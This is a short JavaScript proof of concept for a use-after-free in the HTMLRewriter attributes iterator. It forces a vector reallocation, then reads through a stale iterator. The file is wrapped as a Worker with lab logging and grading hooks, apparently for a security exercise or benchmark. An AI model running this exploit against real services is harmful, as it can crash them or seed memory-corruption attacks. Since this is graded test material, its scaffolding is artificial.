// HTMLRewriter AttributesIterator UAF - Minimal PoC
// Force Vec reallocation by adding attributes, then read from stale iterator

async function exploit() {
  console.log("=== HTMLRewriter Iterator UAF PoC ===\n");
  
  const html = `<div a="1" b="2" c="3">test</div>`;
  let result = null;
  
  const rewriter = new HTMLRewriter().on('div', {
    element(el) {
      // Get iterator (holds raw pointers to Vec memory)
      const iter = el.attributes[Symbol.iterator]();
      
      // Read first attribute, advance iterator
      const first = iter.next();
      console.log(`[1] First attr: ${first.value?.[0]}=${first.value?.[1]}`);
      
      // Force Vec reallocation by adding MANY new attributes
      console.log(`[2] Adding 10000 attributes to force reallocation...`);
      for (let i = 0; i < 10000; i++) {
        el.setAttribute(`x${i}`, 'A'.repeat(100));
      }
      
      // Iterator now points to potentially FREED memory!
      console.log(`[3] Reading from (potentially freed) iterator...`);
      const second = iter.next();
      console.log(`[4] Second attr: ${second.value?.[0]}=${second.value?.[1]?.slice(0,50)}`);
      
      result = { first: first.value, second: second.value };
    }
  });

  await rewriter.transform(new Response(html)).text();
  return result;
}


// ==== lab 附加（与公开 PoC 的唯一差异；PoC 逻辑本身原样）====
// [access] 行供容器内 supervisor 做崩溃归因（有 start 无 done = 崩溃时在途）；
// [award] 行是节点证据成立的持久记录（判分器读 workerd 日志）。
let __seq = 0;
function __access(ev, extra = "") {
  console.log(`[access] id=poc-htmlrw#${ev === "start" ? ++__seq : __seq} ev=${ev}${extra ? " " + extra : ""}`);
}
function __award(node, flag) {
  if (flag) console.log(`[award] node=${node} flag=${flag}`);
}

export default {
  async fetch(request) {
    if (new URL(request.url).pathname === "/health") {
      return new Response(JSON.stringify({ service: "poc-htmlrw", status: "alive" }), { headers: { "Content-Type": "application/json" } });
    }
    __access("start");
    try {
      const result = await exploit();
      return new Response(JSON.stringify(result, null, 2));
    } finally {
      __access("done");
    }
  }
};
